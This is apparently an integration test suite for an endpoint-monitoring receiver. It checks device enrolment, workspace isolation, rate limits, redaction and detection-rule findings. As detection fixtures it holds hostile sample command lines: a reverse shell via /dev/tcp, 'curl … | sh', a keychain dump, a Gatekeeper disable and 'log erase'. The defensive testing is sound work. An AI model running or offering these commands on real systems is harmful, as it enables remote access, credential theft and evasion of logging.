import assert from 'node:assert/strict'
import { randomBytes, randomUUID } from 'node:crypto'
import { test } from 'node:test'
import { Pool } from 'pg'
import { identityFixture } from './helpers/identity-fixture.js'
import { PROCESS_QUERY_NAME, deviceKeyHash, enrolmentCodeHash, newDeviceKey, newEnrolmentCode, parseLogBatch } from '../server/endpoint/contract.js'
import { deviceRules, matchDeviceRules } from '../server/endpoint/detections.js'
import { createEndpointReceiver } from '../server/endpoint/receiver.js'
import { PostgresEndpointStore } from '../server/endpoint/store.js'
import { PostgresStore, StoreNotFoundError } from '../server/storage/postgres-store.js'

const now = () => Math.floor(Date.now() / 1000)
const row = (pid: number, columns: Record<string, unknown> = {}) => ({
  name: PROCESS_QUERY_NAME, action: 'added', unixTime: now(),
  columns: { pid: String(pid), parent: '1', path: '/bin/ls', cmdline: 'ls -la', username: 'synthetic', time: String(now()), ...columns },
})

test('devices can only append to their own workspace, once, within limits', async t => {
  const fixture = await identityFixture()
  const password = randomBytes(36).toString('base64url')
  const { admin, env, workspaceId } = fixture
  const endpointUrl = new URL(env.DATABASE_URL); endpointUrl.username = 'sentinel_endpoint'; endpointUrl.password = password
  const store = new PostgresStore({ connectionString: env.DATABASE_URL, workspaceId, allowLocalInsecure: true, identityEnabled: true })
  const devices = new PostgresEndpointStore({ connectionString: endpointUrl.toString(), allowLocalInsecure: true })
  const raw = (url: string) => { const parsed = new URL(url); parsed.search = ''; return new Pool({ connectionString: parsed.toString(), ssl: false, max: 1 }) }
  const endpointRole = raw(endpointUrl.toString()), appRole = raw(env.DATABASE_URL)
  const app = createEndpointReceiver(devices)
  const other = randomUUID()
  const as = <T>(user: string, workspace: string, run: () => Promise<T>) => store.runInWorkspace(workspace, () => store.runAsActor(user, run))
  const post = (path: string, body: unknown, key?: string) => app.request(`/api/endpoint/v1/${path}`, { method: 'POST', headers: { 'content-type': 'application/json', ...(key ? { authorization: `NodeKey ${key}` } : {}) }, body: JSON.stringify(body) })
  const send = (key: string, data: unknown[]) => post('log', { node_key: key, log_type: 'result', data }, key)
  const enrol = (code: string, name = 'Synthetic Mac') => post('enroll', { enroll_secret: code, host_identifier: 'synthetic', platform_type: '21', host_details: { system_info: { computer_name: name }, os_version: { name: 'macOS', version: '27.2' }, osquery_info: { version: '5.24.1' } } })
  const issue = async (user: string, workspace: string) => {
    const code = newEnrolmentCode()
    return await as(user, workspace, () => store.issueEndpointEnrolment({ id: randomUUID(), codeHash: enrolmentCodeHash(code)! })) ? code : null
  }
  const enrolled = async (user: string, workspace: string, name: string) => {
    const code = await issue(user, workspace); assert.ok(code)
    const response = await enrol(code, name); assert.equal(response.status, 200)
    const key = (await response.json() as { node_key: string }).node_key
    const device = (await as(user, workspace, () => store.listEndpoints())).find(item => item.hostName === name); assert.ok(device)
    return { key, id: device.id }
  }
  const stored = async (workspace: string) => Number((await admin.query('SELECT count(*) FROM endpoint_processes WHERE workspace_id=$1', [workspace])).rows[0].count)
  const resetRate = () => admin.query('UPDATE endpoint_credentials SET request_count=0')
  t.after(async () => { await Promise.all([store.close(), devices.close(), endpointRole.end(), appRole.end()]); await fixture.close() })

  await fixture.cli('db/endpoint-setup.ts', [], { SENTINEL_ENDPOINT_DB_PASSWORD: password })
  await admin.query('INSERT INTO workspaces(id,name) VALUES ($1,$2)', [other, 'Other synthetic workspace'])
  for (const [id, workspace, role] of [['owner-a', workspaceId, 'admin'], ['viewer-a', workspaceId, 'viewer'], ['owner-b', other, 'admin']]) {
    await admin.query('INSERT INTO sentinel_identity."user"(id,name,email,"emailVerified") VALUES ($1,$1,$2,true)', [id, `${id}@example.test`])
    await admin.query('INSERT INTO sentinel_identity.memberships(user_id,workspace_id,role) VALUES ($1,$2,$3)', [id, workspace, role])
  }

  await t.test('the device role reads nothing and cannot administer; the app role cannot act as a device', async () => {
    const tables = (await admin.query<{ name: string }>("SELECT format('%I.%I',schemaname,tablename) AS name FROM pg_tables WHERE schemaname IN ('public','sentinel_identity')")).rows
    assert.ok(tables.length > 15)
    for (const { name } of tables) await assert.rejects(endpointRole.query(`SELECT 1 FROM ${name} LIMIT 1`), { code: '42501' }, name)
    const callable = (await admin.query<{ name: string }>("SELECT p.proname AS name FROM pg_proc p JOIN pg_namespace n ON n.oid=p.pronamespace WHERE p.prosecdef AND n.nspname IN ('public','sentinel_identity') AND has_function_privilege('sentinel_endpoint',p.oid,'EXECUTE') ORDER BY 1")).rows
    assert.deepEqual(callable.map(item => item.name), ['authorize_endpoint', 'enroll_endpoint', 'ingest_endpoint_processes', 'raise_device_findings', 'report_endpoint_health'])
    for (const sql of ['SELECT * FROM endpoint_credentials', 'SELECT * FROM endpoint_enrolments', "UPDATE endpoints SET status='active'", 'DELETE FROM endpoint_processes', "SELECT * FROM authorize_endpoint('x')"]) await assert.rejects(appRole.query(sql), { code: '42501' }, sql)
    assert.equal((await appRole.query('SELECT * FROM endpoints')).rowCount, 0)
  })

  await t.test('only administrators issue codes, and a code works once', async () => {
    assert.equal(await issue('viewer-a', workspaceId), null)
    assert.equal(await issue('owner-b', workspaceId), null, 'an administrator of another workspace is nobody here')
    const code = await issue('owner-a', workspaceId); assert.ok(code)
    const race = await Promise.all([enrol(code, 'Race'), enrol(code, 'Race')])
    assert.deepEqual(race.map(item => item.status).sort(), [200, 401])
    const late = await issue('owner-a', workspaceId); assert.ok(late)
    await admin.query("UPDATE endpoint_enrolments SET created_at=now()-interval '2 hours', expires_at=now()-interval '1 hour' WHERE code_hash=$1", [enrolmentCodeHash(late)])
    assert.equal((await enrol(late)).status, 401)
    assert.ok(!JSON.stringify((await admin.query('SELECT * FROM endpoint_enrolments')).rows).includes(code), 'codes are stored hashed')
  })

  const a = await enrolled('owner-a', workspaceId, 'Device A')
  const b = await enrolled('owner-b', other, 'Device B')

  await t.test('a new device stores nothing until an administrator of its own workspace approves it', async () => {
    assert.equal((await send(a.key, [row(1)])).status, 403); assert.equal(await stored(workspaceId), 0)
    assert.equal(await as('viewer-a', workspaceId, () => store.approveEndpoint(a.id)), false)
    assert.equal(await as('owner-b', other, () => store.approveEndpoint(a.id)), false)
    assert.equal(await as('owner-a', workspaceId, () => store.approveEndpoint(a.id)), true)
    assert.equal(await as('owner-b', other, () => store.approveEndpoint(b.id)), true)
  })

  await t.test('records land only in the workspace of the key, whatever the device claims', async () => {
    const claim = { ...row(10, { workspace_id: other, endpoint_id: b.id, cmdline: 'tool --password hunter2zz' }), workspace_id: other }
    assert.equal((await send(a.key, [claim])).status, 200)
    assert.equal(await stored(workspaceId), 1); assert.equal(await stored(other), 0)
    const range = { from: new Date(Date.now() - 3_600_000).toISOString(), to: new Date(Date.now() + 60_000).toISOString(), limit: 10 }
    const seen = await as('owner-a', workspaceId, () => store.listEndpointProcesses(a.id, range))
    assert.equal(seen.data[0].commandLine, 'tool --password [redacted]'); assert.equal(seen.data[0].redacted, true)
    await assert.rejects(as('owner-b', other, () => store.listEndpointProcesses(a.id, range)), StoreNotFoundError)
    assert.deepEqual((await as('owner-b', other, () => store.listEndpoints())).map(item => item.id), [b.id])
    assert.equal(await as('owner-b', other, () => store.revokeEndpoint(a.id)), false)
  })

  await t.test('replayed batches add nothing, including at the same moment', async () => {
    const batch = [row(20), row(21)]
    assert.equal((await send(a.key, batch)).status, 200); assert.equal((await send(a.key, batch)).status, 200)
    const direct = [{ event_hash: 'a'.repeat(64), started_at: new Date().toISOString(), pid: 22, parent_pid: null, path: '/bin/x', command_line: '', redacted: false, user_name: null, signing_id: null, code_directory_hash: null }]
    const results = await Promise.all([devices.ingest(deviceKeyHash(a.key)!, direct, 0), devices.ingest(deviceKeyHash(a.key)!, direct, 0)])
    assert.equal(results.reduce((sum, item) => sum + (item?.accepted ?? 0), 0), 1)
    assert.equal(await stored(workspaceId), 4)
  })

  await t.test('old, future and over-limit records are counted, not stored, and the device is told to move on', async () => {
    const replayed = row(29); await send(a.key, [replayed])
    const before = await stored(workspaceId)
    assert.equal((await send(a.key, [row(30, { time: String(now() - 8 * 86_400) }), row(31, { time: String(now() + 3600) }), row(32, { pid: 'bad' })])).status, 200)
    await admin.query("UPDATE endpoint_credentials SET usage_day=(now() AT TIME ZONE 'UTC')::date, usage_events=19999 WHERE endpoint_id=$1", [a.id])
    assert.equal((await send(a.key, [replayed, row(33), row(34), row(35)])).status, 200, 'a resent record must not use up the last place')
    assert.equal(await stored(workspaceId), before + 1)
    assert.equal((await as('owner-a', workspaceId, () => store.listEndpoints())).find(item => item.id === a.id)?.droppedEvents, 5)
    await admin.query("UPDATE endpoint_credentials SET usage_events=0 WHERE endpoint_id=$1", [a.id])
    await admin.query("INSERT INTO endpoints(id,workspace_id,host_name,platform) VALUES ($1,$2,'Busy','linux')", [other, workspaceId])
    await admin.query("INSERT INTO endpoint_credentials(endpoint_id,workspace_id,token_hash,usage_day,usage_events) VALUES ($1,$2,$3,(now() AT TIME ZONE 'UTC')::date,250000)", [other, workspaceId, 'b'.repeat(64)])
    assert.equal((await send(a.key, [row(36)])).status, 200); assert.equal(await stored(workspaceId), before + 1)
    await admin.query('DELETE FROM endpoints WHERE id=$1', [other])
  })

  await t.test('contact is recorded without records, and the reason for silence is kept without the device text', async () => {
    const device = async (workspace: string, user: string, id: string) => { const found = (await as(user, workspace, () => store.listEndpoints())).find(item => item.id === id); assert.ok(found); return found }
    const blocked = await enrolled('owner-a', workspaceId, 'Device C')
    const status = (message: string) => post('log', { node_key: blocked.key, log_type: 'status', data: [{ severity: '0', message }] }, blocked.key)
    const missing = 'Event publisher not enabled: endpointsecurity: EndpointSecurity client lacks user TCC permissions'
    assert.equal((await status(missing)).status, 403)
    const waiting = await device(workspaceId, 'owner-a', blocked.id)
    assert.equal(waiting.condition, 'waiting'); assert.ok(waiting.lastSeenAt, 'a waiting device shows that it is connected')
    assert.equal(await as('owner-a', workspaceId, () => store.approveEndpoint(blocked.id)), true)
    assert.equal((await status('hunter2zz')).status, 200)
    assert.equal((await device(workspaceId, 'owner-a', blocked.id)).condition, 'starting')
    assert.equal((await status(`${missing} hunter2zz`)).status, 200)
    const silent = await device(workspaceId, 'owner-a', blocked.id)
    assert.equal(silent.condition, 'no_records'); assert.equal(silent.cause, 'full_disk_access'); assert.equal(silent.lastRecordAt, null)
    assert.ok(!JSON.stringify((await admin.query('SELECT * FROM endpoints')).rows).includes('hunter2zz'))
    assert.notEqual((await device(workspaceId, 'owner-a', a.id)).cause, 'full_disk_access', 'a report describes only the device whose key sent it')
    assert.equal((await send(blocked.key, [row(59, { time: String(now() - 60) })])).status, 200)
    assert.equal((await device(workspaceId, 'owner-a', blocked.id)).cause, 'full_disk_access', 'a program that started before the report proves nothing')
    assert.equal((await send(blocked.key, [row(60, { time: String(now() + 5) })])).status, 200)
    const fixed = await device(workspaceId, 'owner-a', blocked.id)
    assert.equal(fixed.condition, 'reporting'); assert.equal(fixed.cause, null); assert.equal(fixed.recordsLastDay, 2)
    await devices.reportHealth(deviceKeyHash(blocked.key)!, 'made up' as 'full_disk_access')
    assert.equal((await device(workspaceId, 'owner-a', blocked.id)).condition, 'reporting', 'an unknown reason is ignored')
    assert.equal(await as('owner-a', workspaceId, () => store.revokeEndpoint(blocked.id)), true)
    const seen = (await device(workspaceId, 'owner-a', blocked.id)).lastSeenAt
    assert.equal((await status(missing)).status, 403)
    assert.equal((await device(workspaceId, 'owner-a', blocked.id)).lastSeenAt, seen, 'a revoked device leaves no trace')
    await admin.query('DELETE FROM endpoints WHERE id=$1', [blocked.id])
  })

  await t.test('a warning sign becomes one finding, with text from the database and no command in it', async () => {
    const found = async (workspace: string, user: string) => (await as(user, workspace, () => store.listFindings(100))).filter(item => item.ruleId.startsWith('VC-DEV-'))
    const alerts = async () => (await admin.query("SELECT rule_id, source, finding_count, email_state FROM finding_alerts WHERE workspace_id=$1 AND rule_id LIKE 'VC-DEV-%' ORDER BY rule_id", [workspaceId])).rows
    const source = `Device: Device A (${a.id.slice(0, 8)})`
    const dump = (pid: number) => row(pid, { path: '/usr/bin/security', cmdline: 'security dump-keychain /Users/private-name/x', username: 'private-name' })
    const first = dump(70)
    await resetRate()
    assert.equal((await send(a.key, [row(69), first])).status, 200)
    const [finding, ...more] = await found(workspaceId, 'owner-a')
    assert.equal(more.length, 0)
    const rule = deviceRules.find(item => item.id === 'VC-DEV-004')!
    assert.deepEqual([finding.ruleId, finding.name, finding.severity, finding.techniqueId, finding.reason, finding.ruleVersion, finding.source, finding.host], [rule.id, rule.name, rule.severity, rule.techniqueId, rule.rationale, rule.version, source, 'Device A'])
    assert.deepEqual(finding.evidence.slice(0, 2), ['Device: Device A', 'Program: security'])
    const event = (await admin.query("SELECT * FROM events WHERE workspace_id=$1 AND source=$2", [workspaceId, source])).rows
    assert.equal(event.length, 1); assert.doesNotMatch(JSON.stringify([event, finding]), /private-name|dump-keychain|\/usr\/bin/)
    assert.equal(Number(event[0].quota_bytes) > 100, true)
    assert.deepEqual(await alerts(), [{ rule_id: 'VC-DEV-004', source, finding_count: 1, email_state: 'pending' }])
    assert.deepEqual(await found(other, 'owner-b'), [], 'the other workspace sees nothing')

    assert.equal((await send(a.key, [first, dump(71)])).status, 200)
    assert.equal((await found(workspaceId, 'owner-a')).length, 1, 'an open finding covers the same program')
    await admin.query("UPDATE findings SET status='resolved' WHERE workspace_id=$1 AND rule_id='VC-DEV-004'", [workspaceId])
    assert.equal((await send(a.key, [first])).status, 200)
    assert.equal((await found(workspaceId, 'owner-a')).length, 1, 'a resent record does not come back after it was resolved')
    const batch = parseLogBatch({ log_type: 'result', data: [dump(72)] }); assert.ok(batch.kind === 'result')
    await devices.ingest(deviceKeyHash(a.key)!, batch.rows, 0)
    await Promise.all([1, 2, 3].map(() => devices.raiseFindings(deviceKeyHash(a.key)!, workspaceId, matchDeviceRules(batch.rows))))
    assert.equal((await found(workspaceId, 'owner-a')).length, 2, 'a new start after that is a new finding')

    const spctl = (pid: number, seconds: number) => row(pid, { path: '/usr/sbin/spctl', cmdline: 'spctl --global-disable', time: String(seconds) })
    assert.equal((await send(a.key, [spctl(73, now() - 2 * 86_400)])).status, 200)
    assert.ok(!(await alerts()).some(item => item.rule_id === 'VC-DEV-005'), 'too old for an alert')
    assert.equal((await send(a.key, [spctl(74, now())])).status, 200)
    assert.ok((await alerts()).some(item => item.rule_id === 'VC-DEV-005'), 'a record that arrives late must not hide a new one')
    await admin.query('DELETE FROM endpoint_processes WHERE workspace_id=$1 AND pid=73', [workspaceId])

    assert.ok(!(await as('owner-a', workspaceId, () => store.listSourceHealth())).some(item => item.source.startsWith('Device: ')), 'a device is not a connected app')
    assert.ok(!(await as('owner-a', workspaceId, () => store.analytics())).sources.some(item => item.source.startsWith('Device: ')))
  })

  await t.test('every rule has the same text in the code and in the database', async () => {
    const example: Record<string, [string, string]> = {
      'VC-DEV-001': ['/bin/sh', 'sh -c curl https://example.test | sh'], 'VC-DEV-002': ['/bin/bash', 'bash -i >& /dev/tcp/192.0.2.1/80 0>&1'], 'VC-DEV-003': ['/usr/bin/osascript', 'osascript -e hidden answer'],
      'VC-DEV-004': ['/bin/cp', 'cp login.keychain-db x'], 'VC-DEV-005': ['/usr/sbin/spctl', 'spctl --global-disable'], 'VC-DEV-006': ['/usr/bin/xattr', 'xattr -c x'], 'VC-DEV-007': ['/usr/bin/log', 'log erase'], 'VC-DEV-008': ['/bin/launchctl', 'launchctl load /tmp/x'],
    }
    await resetRate()
    assert.equal((await send(a.key, deviceRules.map((rule, index) => row(700 + index, { path: example[rule.id][0], cmdline: example[rule.id][1] })))).status, 200)
    for (const rule of deviceRules) {
      const saved = (await admin.query('SELECT name, severity, technique_id, reason, rule_version FROM findings WHERE workspace_id=$1 AND rule_id=$2', [workspaceId, rule.id])).rows
      assert.ok(saved.length, rule.id)
      for (const item of saved) assert.deepEqual(item, { name: rule.name, severity: rule.severity, technique_id: rule.techniqueId, reason: rule.rationale, rule_version: rule.version })
    }
  })

  await t.test('a receiver that is taken over cannot invent findings, and one device cannot flood a workspace', async () => {
    const count = async (workspace = workspaceId) => Number((await admin.query("SELECT count(*) FROM findings WHERE workspace_id=$1 AND rule_id LIKE 'VC-%'", [workspace])).rows[0].count)
    const call = (key: string, matches: unknown) => endpointRole.query('SELECT public.raise_device_findings($1,$2::jsonb) AS raised', [key, JSON.stringify(matches)])
    const hash = deviceKeyHash(a.key)!, mine = (await admin.query('SELECT event_hash FROM endpoint_processes WHERE endpoint_id=$1 LIMIT 1', [a.id])).rows[0].event_hash
    const before = await count(), beforeOther = await count(other)
    for (const matches of [[{ event_hash: 'c'.repeat(64), rule_id: 'VC-DEV-004' }], [{ event_hash: mine, rule_id: 'VC-999', name: 'Invented' }], [], ['x', 1, null].map(rule_id => ({ rule_id }))]) assert.equal((await call(hash, matches)).rows[0].raised, 0)
    assert.equal((await call(deviceKeyHash(b.key)!, [{ event_hash: mine, rule_id: 'VC-DEV-004' }])).rows[0].raised, 0, 'a record of another device')
    assert.equal((await call('0'.repeat(64), [{ event_hash: mine, rule_id: 'VC-DEV-004' }])).rows[0].raised, 0)
    for (const matches of [{}, null, Array.from({ length: 201 }, () => ({}))]) await assert.rejects(call(hash, matches))
    assert.deepEqual([await count(), await count(other)], [before, beforeOther])
    await assert.rejects(endpointRole.query('SELECT public.workspace_is_over_limit($1)', [workspaceId]), { code: '42501' })

    await resetRate()
    for (let round = 0; round < 3; round++) assert.equal((await send(b.key, Array.from({ length: 12 }, (_, index) => row(800 + round * 20 + index, { path: `/tmp/${round}/${index}/xattr`, cmdline: 'xattr -c x' })))).status, 200)
    assert.equal(await count(other), beforeOther + 1, 'one program, one finding')
    await admin.query("UPDATE findings SET status='resolved' WHERE workspace_id=$1", [other])
    for (let round = 0; round < 14; round++) { await send(b.key, [row(900 + round, { path: '/usr/bin/xattr', cmdline: 'xattr -c x' })]); await admin.query("UPDATE findings SET status='resolved' WHERE workspace_id=$1", [other]) }
    assert.equal(await count(other), beforeOther + 10, 'ten a day for one rule and device')
    assert.equal((await send(b.key, [row(950, { path: '/usr/bin/log', cmdline: 'log erase' })])).status, 200)
    assert.equal(await count(other), beforeOther + 11, 'another rule still gets through')
  })

  await t.test('a long device name still fits the event filter, and only one connection waits for each workspace', async () => {
    const long = await enrolled('owner-a', workspaceId, 'N'.repeat(255))
    assert.equal(await as('owner-a', workspaceId, () => store.approveEndpoint(long.id)), true)
    assert.equal((await send(long.key, [row(970, { path: '/usr/bin/log', cmdline: 'log erase' })])).status, 200)
    const { source } = (await admin.query("SELECT source FROM events WHERE workspace_id=$1 AND source LIKE 'Device: NNN%'", [workspaceId])).rows[0]
    assert.equal(source.length, 79)
    const holder = await admin.connect()
    try {
      await holder.query('BEGIN'); await holder.query('SELECT pg_advisory_xact_lock(hashtextextended($1, 74203031))', [workspaceId])
      const waiting = Array.from({ length: 12 }, () => devices.raiseFindings(deviceKeyHash(a.key)!, workspaceId, []))
      await new Promise(resolve => setTimeout(resolve, 100))
      const begun = Date.now(); assert.ok(await devices.authorize(deviceKeyHash(b.key)!)); assert.ok(Date.now() - begun < 1000)
      await holder.query('ROLLBACK'); await Promise.all(waiting)
    } finally { holder.release() }
    await admin.query('DELETE FROM endpoint_processes WHERE endpoint_id=$1', [long.id])
  })

  await t.test('devices are left out when storage is shared between apps', async () => {
    const body = (await admin.query("SELECT prosrc FROM pg_proc WHERE proname='make_room_for_events'")).rows[0].prosrc as string
    assert.match(body, /NOT LIKE 'Device: %'/); assert.match(body, /GREATEST\(count\(\*\)/)
  })

  await t.test('a full workspace keeps the record, says so, and does not make the device resend', async () => {
    const limits = (await admin.query('SELECT max_events FROM workspaces WHERE id=$1', [other])).rows[0].max_events
    await admin.query('UPDATE workspaces SET max_events=(SELECT count(*) FROM events WHERE workspace_id=$1) WHERE id=$1', [other])
    const events = Number((await admin.query('SELECT count(*) FROM events WHERE workspace_id=$1', [other])).rows[0].count)
    await resetRate()
    assert.equal((await send(b.key, [row(960, { path: '/bin/launchctl', cmdline: 'launchctl load /tmp/x' })])).status, 200)
    assert.equal(Number((await admin.query('SELECT count(*) FROM events WHERE workspace_id=$1', [other])).rows[0].count), events)
    assert.equal((await admin.query("SELECT 1 FROM endpoint_processes WHERE workspace_id=$1 AND pid=960", [other])).rowCount, 1)
    assert.equal((await admin.query("SELECT 1 FROM finding_alerts WHERE workspace_id=$1 AND rule_id='VC-STORAGE-FULL'", [other])).rowCount, 1)
    await admin.query('UPDATE workspaces SET max_events=$2 WHERE id=$1', [other, limits])
  })

  await t.test('one app that floods a workspace cannot silence the devices in it', async () => {
    const limits = (await admin.query('SELECT max_events FROM workspaces WHERE id=$1', [other])).rows[0].max_events
    await admin.query("DELETE FROM findings WHERE workspace_id=$1", [other])
    await admin.query(`INSERT INTO events(id,workspace_id,event_id,timestamp,received_at,event,source,host,severity,outcome,attributes,quota_bytes)
      SELECT gen_random_uuid(),$1,'flood-'||n,now()-interval '3 hours',now()-interval '3 hours','Sign-in failed','only-app','synthetic','low','failure','{"category":"authentication"}',100 FROM generate_series(1,200) n`, [other])
    await admin.query('UPDATE workspaces SET max_events=(SELECT count(*) FROM events WHERE workspace_id=$1) WHERE id=$1', [other])
    await resetRate()
    assert.equal((await send(b.key, [row(961, { path: '/usr/bin/log', cmdline: 'log erase' })])).status, 200)
    assert.equal((await admin.query("SELECT 1 FROM findings WHERE workspace_id=$1 AND rule_id='VC-DEV-007'", [other])).rowCount, 1)
    await admin.query("DELETE FROM events WHERE workspace_id=$1 AND source='only-app'", [other])
    await admin.query('UPDATE workspaces SET max_events=$2 WHERE id=$1', [other, limits])
  })

  await t.test('paging covers every record once', async () => {
    await resetRate(); await send(a.key, Array.from({ length: 7 }, (_, index) => row(100 + index)))
    const range = { from: new Date(Date.now() - 3_600_000).toISOString(), to: new Date(Date.now() + 60_000).toISOString(), limit: 3 }
    const ids: string[] = []
    let cursor: string | undefined
    do {
      const page = await as('owner-a', workspaceId, () => store.listEndpointProcesses(a.id, { ...range, cursor }))
      ids.push(...page.data.map(item => item.id)); cursor = page.nextCursor ?? undefined
    } while (cursor)
    assert.equal(ids.length, await stored(workspaceId)); assert.equal(new Set(ids).size, ids.length)
  })

  await t.test('the per-minute allowance holds across requests', async () => {
    const second = Number((await admin.query('SELECT extract(second FROM clock_timestamp()) AS s')).rows[0].s)
    if (second > 50) await new Promise(resolve => setTimeout(resolve, (61 - second) * 1000))
    await resetRate()
    const statuses: number[] = []
    for (let index = 0; index < 32; index++) statuses.push((await send(a.key, [])).status)
    assert.equal(statuses.filter(status => status === 200).length, 30); assert.equal(statuses.at(-1), 429)
  })

  await t.test('retention removes activity after 14 days on the write path and in the maintenance job', async () => {
    await resetRate()
    await admin.query("UPDATE endpoint_processes SET received_at=now()-interval '15 days' WHERE workspace_id=$1 AND pid=20", [workspaceId])
    await send(a.key, [row(200)])
    assert.equal((await admin.query('SELECT 1 FROM endpoint_processes WHERE workspace_id=$1 AND pid=20', [workspaceId])).rowCount, 0)
    await admin.query("UPDATE endpoint_processes SET received_at=now()-interval '15 days' WHERE workspace_id=$1 AND pid=21", [workspaceId])
    await admin.query('UPDATE workspaces SET max_audit_entries=(SELECT count(*) FROM audit_entries WHERE workspace_id=$1) WHERE id=$1', [workspaceId])
    await fixture.cli('db/retention.ts', ['--apply'])
    await admin.query('UPDATE workspaces SET max_audit_entries=100000 WHERE id=$1', [workspaceId])
    assert.equal((await admin.query('SELECT 1 FROM endpoint_processes WHERE workspace_id=$1 AND pid=21', [workspaceId])).rowCount, 0)
  })

  await t.test('revoking stops a device at once, even with a full audit log, and cannot be undone by the device', async () => {
    const code = await issue('owner-a', workspaceId); assert.ok(code)
    await admin.query('UPDATE workspaces SET max_audit_entries=(SELECT count(*) FROM audit_entries WHERE workspace_id=$1) WHERE id=$1', [workspaceId])
    assert.equal((await enrol(code)).status, 401, 'a device cannot join without leaving an audit record')
    assert.equal(await as('viewer-a', workspaceId, () => store.revokeEndpoint(a.id)), false)
    assert.equal(await as('owner-a', workspaceId, () => store.revokeEndpoint(a.id)), true)
    await resetRate(); const before = await stored(workspaceId)
    assert.equal((await send(a.key, [row(300)])).status, 403)
    assert.equal(await devices.ingest(deviceKeyHash(a.key)!, [], 0), null, 'storage rechecks the status itself')
    assert.equal(await stored(workspaceId), before)
    assert.equal(await as('owner-a', workspaceId, () => store.approveEndpoint(a.id)), false, 'a revoked device must enrol again')
    assert.equal((await send(b.key, [row(301)])).status, 200, 'other workspaces are unaffected')
    const actions = (await admin.query("SELECT action FROM audit_entries WHERE workspace_id=$1 AND action LIKE 'endpoint.%'", [workspaceId])).rows.map(item => item.action)
    for (const action of ['endpoint.code_issued', 'endpoint.enrolled', 'endpoint.approved', 'endpoint.revoked']) assert.ok(actions.includes(action), action)
  })

  await t.test('runtime roles cannot create temporary objects, and every definer function lists the temporary schema last', async () => {
    for (const role of ['sentinel_endpoint', 'sentinel_app']) assert.equal((await admin.query("SELECT has_database_privilege($1, current_database(), 'TEMPORARY') AS ok", [role])).rows[0].ok, false, role)
    const unsafe = await admin.query("SELECT proname FROM pg_proc WHERE prosecdef AND proname LIKE '%endpoint%' AND NOT array_to_string(proconfig, ',') LIKE '%pg_temp'")
    assert.deepEqual(unsafe.rows, [])
  })

  await t.test('stored bytes are capped as well as rows', async () => {
    await admin.query("UPDATE endpoint_credentials SET window_start=NULL, usage_events=0, usage_bytes=0 WHERE endpoint_id=$1", [b.id])
    const owner = (await admin.query('SELECT workspace_id FROM endpoints WHERE id=$1', [b.id])).rows[0].workspace_id
    const limit = (await admin.query('SELECT max_event_bytes FROM workspaces WHERE id=$1', [owner])).rows[0].max_event_bytes
    await admin.query('UPDATE workspaces SET max_event_bytes=40000 WHERE id=$1', [owner])
    const before = await stored(owner)
    assert.equal((await send(b.key, Array.from({ length: 5 }, (_, index) => row(400 + index, { cmdline: `tool ${'x '.repeat(750)}` })))).status, 200)
    assert.equal(await stored(owner), before + 2, 'half of an 8,000 byte day holds two records of about 1,900 bytes')
    const [limited] = await as('owner-b', other, () => store.listEndpoints())
    assert.equal(limited.condition, 'no_records'); assert.equal(limited.cause, 'daily_limit')
    const neighbour = await enrolled('owner-b', other, 'Device D')
    assert.equal(await as('owner-b', other, () => store.approveEndpoint(neighbour.id)), true)
    assert.equal((await send(neighbour.key, [row(420)])).status, 200)
    assert.equal(await stored(owner), before + 3, 'one noisy device leaves room for the others')
    await admin.query('UPDATE workspaces SET max_event_bytes=$2 WHERE id=$1', [owner, limit])
  })

  await t.test('maintenance on a workspace cannot delay a revocation', async () => {
    const holder = await admin.connect()
    try {
      await holder.query('BEGIN'); await holder.query('SELECT pg_advisory_xact_lock(hashtextextended($1::text, 74203031))', [workspaceId])
      const spare = crypto.randomUUID()
      await admin.query("INSERT INTO endpoints(id,workspace_id,host_name,platform) VALUES ($1,$2,'Spare','linux')", [spare, workspaceId])
      assert.equal(await as('owner-a', workspaceId, () => store.revokeEndpoint(spare)), true)
    } finally { await holder.query('ROLLBACK'); holder.release() }
  })

  await t.test('a store given the application role refuses to run', async () => {
    const wrong = new PostgresEndpointStore({ connectionString: env.DATABASE_URL, allowLocalInsecure: true })
    try { await assert.rejects(wrong.authorize(deviceKeyHash(newDeviceKey())!), /not restricted/) } finally { await wrong.close() }
  })
})
